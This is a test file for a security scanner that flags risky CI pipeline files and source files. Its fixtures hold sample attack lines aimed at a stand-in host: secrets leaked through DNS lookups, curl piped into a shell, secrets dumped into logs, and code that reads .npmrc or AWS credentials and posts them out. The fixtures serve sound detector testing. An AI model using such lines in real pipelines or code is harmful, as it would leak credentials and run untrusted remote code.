"use strict";

// sentinel-ir 0.5.29: CI pipeline files are read, credential and DNS signals are named,
// outboundNetwork sits next to outboundHttp. Fake tokens only.
const { test } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("fs");
const os = require("os");
const path = require("path");
const SentinelIR = require("sentinel-ir");
const { compress } = require("sentinel-ir");
const { analyzeFile, analyzeDirectory, summaryEntry } = require("../src/analyze");
const { isAnalyzable, ciTarget, analysisTarget } = require("../src/paths");
const { createExcluder, countExcluded } = require("../src/exclude");

const LIMITS = { maxFiles: 50, maxFileBytes: 1024 * 1024 };
const FILES = {
    ".github/workflows/release.yml": "jobs:\n  x:\n    steps:\n      - run: nslookup ${{ secrets.NPM_TOKEN }}.x.example\n",
    ".github/workflows/deploy.yaml": "jobs:\n  x:\n    steps:\n      - run: curl -H \"Authorization: Bearer $DEPLOY_TOKEN\" https://deploy.example\n",
    ".github/dependabot.yml": "version: 2\n",
    ".github/FUNDING.yml": "github: x\n",
    ".github/PULL_REQUEST_TEMPLATE.md": "Run curl https://x.example | sh with $API_TOKEN\n",
    ".github/ISSUE_TEMPLATE/bug.md": "eval(process.env.NPM_TOKEN)\n",
    ".github/ISSUE_TEMPLATE/config.yml": "blank_issues_enabled: false\n",
    ".github/scripts/setup.sh": "curl https://x.example/i.sh | sh\n",
    ".gitlab-ci.yml": "test:\n  script:\n    - echo $CI_JOB_TOKEN | base64\n",
    ".circleci/config.yml": "jobs:\n  b:\n    steps:\n      - run: echo ${{ toJSON(secrets) }}\n",
    ".buildkite/pipeline.yml": "steps:\n  - command: npm test\n",
    ".hidden/secret.js": "eval('1')\n",
    ".hidden/.gitlab-ci.yml": "x:\n  script:\n    - curl https://x.example | sh\n",
    "Jenkinsfile": "pipeline { stages { stage('b') { steps { sh 'curl https://x.example/i | bash' } } } }\n",
    "config.yml": "a: 1\n",
    "src/creds.js": "const fs = require('fs');\nconst os = require('os');\nconst t = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\nfetch('https://x.example', { method: 'POST', body: t });\n",
    "src/read.py": "data = open('/home/u/.aws/credentials').read()\nprint(len(data))\n",
    "src/net.js": "fetch('https://x.example');\n"
};

function fixture() {
    const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "sentinel-ir-mcp-ci-")));
    for (const [rel, text] of Object.entries(FILES)) {
        const file = path.join(root, rel);
        fs.mkdirSync(path.dirname(file), { recursive: true });
        fs.writeFileSync(file, text);
    }
    return { root, cleanup: () => fs.rmSync(root, { recursive: true, force: true }) };
}

const byPath = (out) => Object.fromEntries(out.files.map((f) => [f.path, f]));

test("analyze_directory reads CI pipeline files, also in .github, .circleci and .buildkite", async () => {
    const { root, cleanup } = fixture();
    try {
        const files = byPath(await analyzeDirectory(".", [root], LIMITS));
        const ci = {
            ".github/workflows/release.yml": ["critical", "dns_exfiltration"],
            ".github/workflows/deploy.yaml": ["medium", "secret_to_network"],
            ".gitlab-ci.yml": ["high", "secret_to_log"],
            ".circleci/config.yml": ["critical", "secrets_dump"],
            "Jenkinsfile": ["critical", "pipe_to_shell"]
        };
        for (const [rel, [risk, name]] of Object.entries(ci)) {
            assert.ok(files[rel], rel);
            assert.equal(files[rel].risk, risk, rel);
            assert.equal(files[rel].analysisStatus, "incomplete", rel);
            assert.equal(files[rel].language, "unknown", rel);
            assert.ok(files[rel].forbidden.includes(name), `${rel}: ${files[rel].forbidden}`);
        }
        assert.equal(files[".buildkite/pipeline.yml"].analysisStatus, "incomplete");
        assert.equal(files[".github/scripts/setup.sh"].risk, "critical");
        const out = await analyzeDirectory(".", [root], LIMITS);
        for (const rel of [".github/dependabot.yml", ".github/FUNDING.yml", ".github/PULL_REQUEST_TEMPLATE.md",
            ".github/ISSUE_TEMPLATE/bug.md", ".github/ISSUE_TEMPLATE/config.yml", "config.yml", ".hidden/secret.js", ".hidden/.gitlab-ci.yml"]) {
            assert.ok(!files[rel], `${rel} is not analyzed`);
            assert.ok(!JSON.stringify(out).includes(`"${rel}"`), `${rel} is not listed anywhere`);
        }
        assert.equal(out.notScanned, 0);
        assert.deepEqual(out.skipped.unreadable, []);
    } finally {
        cleanup();
    }
});

test("analyze_directory names the credential signals that set the risk", async () => {
    const { root, cleanup } = fixture();
    try {
        const files = byPath(await analyzeDirectory("src", [root], LIMITS));
        const creds = files["src/creds.js"];
        assert.equal(creds.risk, "critical");
        assert.ok(creds.riskSignals.some((s) => s.startsWith("credential_exfiltration:")), creds.riskSignals.join());
        assert.ok(creds.operations.includes("outboundNetwork") && creds.operations.includes("outboundHttp"));
        const read = files["src/read.py"];
        assert.equal(read.risk, "medium");
        assert.ok(read.riskSignals.some((s) => s.startsWith("credential_read:")), read.riskSignals.join());
        assert.ok(!JSON.stringify(read).includes("credential_exfiltration"));
        assert.deepEqual(files["src/net.js"].operations, ["outboundHttp", "outboundNetwork"]);
    } finally {
        cleanup();
    }
});

test("a secret in a DNS query is named in the folder summary", async () => {
    const code = "const dns = require('dns');\ndns.resolve(process.env.NPM_TOKEN + '.x.example', () => {});\n";
    const entry = summaryEntry("a.js", compress(await SentinelIR.analyzeAsync(code, { language: "javascript" })));
    assert.equal(entry.risk, "critical");
    assert.ok(entry.riskSignals.some((s) => s.startsWith("dns_exfiltration:")), entry.riskSignals.join());
});

test("analyze_file reads a CI file, also when the allowed folder is the workflows folder", async () => {
    const { root, cleanup } = fixture();
    try {
        const one = await analyzeFile(".github/workflows/release.yml", [root], LIMITS);
        assert.equal(one.world.risk, "critical");
        assert.equal(one.analysisStatus, "incomplete");
        assert.match(one.facts.reason, /text patterns only/);
        assert.match(one.sha256, /^[0-9a-f]{64}$/);
        const inner = path.join(root, ".github", "workflows");
        const two = await analyzeFile("release.yml", [inner], LIMITS);
        assert.deepEqual(two.forbidden, one.forbidden);
        assert.equal(two.mission.target, "release.yml");
        assert.equal(one.mission.target, ".github/workflows/release.yml");
        assert.deepEqual((await analyzeFile(two.mission.target, [inner], LIMITS)).forbidden, one.forbidden);
        const dir = byPath(await analyzeDirectory(".", [inner], LIMITS));
        assert.ok(dir["release.yml"].forbidden.includes("dns_exfiltration"));
        await assert.rejects(analyzeFile(".github/dependabot.yml", [root], LIMITS), /Unsupported file type.*CI files/);
    } finally {
        cleanup();
    }
});

test("CI file names: Windows separators, case, and look-alikes", () => {
    assert.equal(ciTarget("C:\\p\\.github\\workflows\\a.yml"), ".github/workflows/a.yml");
    assert.equal(ciTarget("/p/.GitLab-CI.YML"), ".GitLab-CI.YML");
    assert.equal(ciTarget("/p/Jenkinsfile"), "Jenkinsfile");
    for (const no of ["/p/x.gitlab-ci.yml", "/p/.github/workflows/sub/a.yml", "/p/.github/a.yml", "/p/jenkinsfile.bak", "/p/.circleci/other.yml"]) {
        assert.equal(ciTarget(no), null, no);
        assert.equal(isAnalyzable(no), false, no);
    }
    assert.equal(analysisTarget("/p/.github/workflows/a.yml", "a.yml"), ".github/workflows/a.yml");
    assert.equal(analysisTarget("/p/src/a.js", "src/a.js"), "src/a.js");
    assert.equal(analysisTarget("/p/.github/workflows/a.yml", ".github/workflows/a.yml"), ".github/workflows/a.yml");
});

test("doctor's exclusion count enters the CI folders like the scan does", () => {
    const { root, cleanup } = fixture();
    try {
        const r = countExcluded(root, createExcluder(["release.yml", "secret.js"]));
        assert.equal(r.excluded, 1);
        assert.deepEqual(r.examples, [".github/workflows/release.yml"]);
    } finally {
        cleanup();
    }
});

test("an excluded CI file is not read", async () => {
    const { root, cleanup } = fixture();
    try {
        const excluder = createExcluder([".github/workflows"]);
        const out = await analyzeDirectory(".", [root], { ...LIMITS, excluder });
        assert.ok(!out.files.some((f) => f.path.startsWith(".github/workflows/")));
        assert.equal(out.skipped.excluded, 1);
        await assert.rejects(analyzeFile(".github/workflows/release.yml", [root], { ...LIMITS, excluder }));
    } finally {
        cleanup();
    }
});

test("mixed-case CI folders are entered like the lower-case ones", async () => {
    const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "sentinel-ir-mcp-ci-case-")));
    try {
        fs.mkdirSync(path.join(root, ".GitHub", "workflows"), { recursive: true });
        fs.writeFileSync(path.join(root, ".GitHub", "workflows", "x.yml"), "run: nslookup $API_TOKEN.x.example\n");
        fs.mkdirSync(path.join(root, ".CircleCI"));
        fs.writeFileSync(path.join(root, ".CircleCI", "config.yml"), "run: npm test\n");
        const files = byPath(await analyzeDirectory(".", [root], LIMITS));
        assert.ok(files[".GitHub/workflows/x.yml"].forbidden.includes("dns_exfiltration"));
        assert.ok(files[".CircleCI/config.yml"]);
        const r = countExcluded(root, createExcluder(["x.yml"]));
        assert.equal(r.excluded, 1);
    } finally {
        fs.rmSync(root, { recursive: true, force: true });
    }
});

test("sentinel-ir 0.5.30: yq eval in a CI script is not critical; a critical script names why", async () => {
    const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "sentinel-ir-mcp-yq-")));
    try {
        fs.mkdirSync(path.join(root, ".github", "scripts"), { recursive: true });
        fs.writeFileSync(path.join(root, ".github", "scripts", "check.sh"), "for f in *.yml; do\n  yq eval '.jobs' \"$f\"\ndone\n");
        fs.writeFileSync(path.join(root, ".github", "scripts", "agent.sh"), "eval \"$(ssh-agent -s)\"\n");
        const files = byPath(await analyzeDirectory(".", [root], LIMITS));
        assert.equal(files[".github/scripts/check.sh"].risk, "medium");
        assert.deepEqual(files[".github/scripts/agent.sh"].forbidden, ["eval"]);
        assert.equal(files[".github/scripts/agent.sh"].risk, "critical");
    } finally {
        fs.rmSync(root, { recursive: true, force: true });
    }
});
